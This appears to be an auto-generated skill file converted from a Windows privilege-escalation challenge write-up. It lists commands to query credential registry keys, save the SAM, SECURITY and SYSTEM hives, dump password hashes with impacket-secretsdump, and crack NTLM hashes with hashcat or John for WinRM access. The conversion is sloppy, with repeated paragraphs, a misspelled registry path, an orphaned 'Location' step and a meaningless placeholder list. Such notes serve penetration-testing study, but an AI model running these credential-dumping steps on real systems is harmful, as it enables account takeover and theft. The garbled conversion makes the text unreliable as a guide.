---
id: challenge-windows-privesc-with-registry-keys-bdec35
name: windows privesc with registry keys
description: Find interesting registry or values in registry keys.
category: pwn
triggers: [windows privesc with registry keys, general, unknown, windows, privesc, registry, keys]
tools: [file, hashcat, john, evil-winrm]
artifacts: [.txt]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-exploit-notes-a7c3be0ddbc5
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [impacket]
---
# windows privesc with registry keys

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-a7c3be0ddbc5.json` (`TECH-8DB9A664AD9D464A`)
**Source validation:** `imported`

## When to use

- windows privesc with registry keys
- general
- Unknown

## Steps

### 1. Investigation

Find interesting registry or values in registry keys.

```bash
# OS Version
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion"
# User credentials
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\Currentversion\Winlogon"
# Computer Name
reg query "HKLM\SYSTEM\CurrentControlSet\Control\ComputerName\ComputerName"
# Time Zone
reg query "HKLM\SYSTEM\CurrentControlSet\Control\TimeZoneInformation"
# Network Interface
reg query "HKLM\SYSTEM\CurrentControlSet\Services\Tcpip\Parameters\Interfaces"
# Connected Networks
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\NetworkList"

# Autoruns
reg query "HKLM\Software\Microsoft\Windows\CurrentVersion\Run"
reg query "HKLM\Software\Microsoft\Windows\CurrentVersion\RunOnce"
reg query "HKLM\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\Run"
reg query "HKLM\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\RunOnce"
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Run"
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\RunOnce"
reg query "HKCU\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\Run"
reg query "HKCU\Software\Wow6432Npde\Microsoft\Windows\CurrentVersion\RunOnce"

# SAM user information
reg query "HKLM\SAM\Domains\Account\Users"
reg query "HKCU\SAM\Domains\Account\Users"

# External Devices
reg query "HKLM\SYSTEM\CurrentControlSet\Enum\USBSTOR"
reg query "HKLM\SYSTEM\CurrentControlSet\Enum\USB"
```

### 2. Reveal Password from Registry Hives

A hive is a logical group of keys, subkeys, and values in the registry that has a set of supporting files loaded into memory when the operating system is started or a user logs in. If the current user has SeBackupPrivilege or can access to registry hives, the password hashes can be dumped. Copy three hives (SAM, SECURITY, SYSTEM) to arbitrary direcotyr where we can access. After that, we can dump password hashes from hives.

```bash
# save: Saves a copy of specified subkeys, entries, and values of the registry in a specified file.
# HKLM: HKEY_LOCAL_MACHINE
reg save HKLM\sam c:\Users\\Desktop\sam.save
reg save HKLM\security c:\Users\\Desktop\security.save # this is optional
reg save HKLM\system c:\Users\\Desktop\system.save
```

### 3. Reveal Password from Registry Hives (command 2)

A hive is a logical group of keys, subkeys, and values in the registry that has a set of supporting files loaded into memory when the operating system is started or a user logs in. If the current user has SeBackupPrivilege or can access to registry hives, the password hashes can be dumped. Copy three hives (SAM, SECURITY, SYSTEM) to arbitrary direcotyr where we can access. After that, we can dump password hashes from hives.

```bash
impacket-secretsdump -sam sam.save -system system.save -security security.save LOCAL
# or without security hive
impacket-secretsdump -sam sam.save -system system.save LOCAL
```

### 4. Crack Hashes

After dumping hashes, we can crack them. First, we extract NTLM from the hash. For example, the dumped hash is below. We need only the right string "zyxwvuts…", so extract it to a text file as below. Now crack it using Hashcat or John The Ripper. See more details here. If we get the password, we can use it for abusing the target machine. For example, we can use it to WinRM as below.

```bash
Administrator:500:abcdefghi...:zyxwvuts...:::
```

### 5. Crack Hashes (command 2)

After dumping hashes, we can crack them. First, we extract NTLM from the hash. For example, the dumped hash is below. We need only the right string "zyxwvuts…", so extract it to a text file as below. Now crack it using Hashcat or John The Ripper. See more details here. If we get the password, we can use it for abusing the target machine. For example, we can use it to WinRM as below.

```bash
echo -n "zyxwvuts..." > hash.txt
```

### 6. Crack Hashes (command 3)

After dumping hashes, we can crack them. First, we extract NTLM from the hash. For example, the dumped hash is below. We need only the right string "zyxwvuts…", so extract it to a text file as below. Now crack it using Hashcat or John The Ripper. See more details here. If we get the password, we can use it for abusing the target machine. For example, we can use it to WinRM as below.

```bash
# Hashcat
# -m 1000: mode NTLM
hashcat -m 1000 hash.txt wordlist.txt

# John The Ripper
john --format=nt --wordlist=wordlist.txt hash.txt
```

### 7. Location

If we cannot found AppData folder in Explorer, click "View" tab and check "Hidden Items".

**Expected:** c:\Users\\AppData\Local\Microsoft\Windows\UsrClass.dat

## Placeholders to review

`HKLM`, `SOFTWARE`, `SYSTEM`, `HKCU`, `SAM`, `USBSTOR`, `HKEY_LOCAL_MACHINE`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
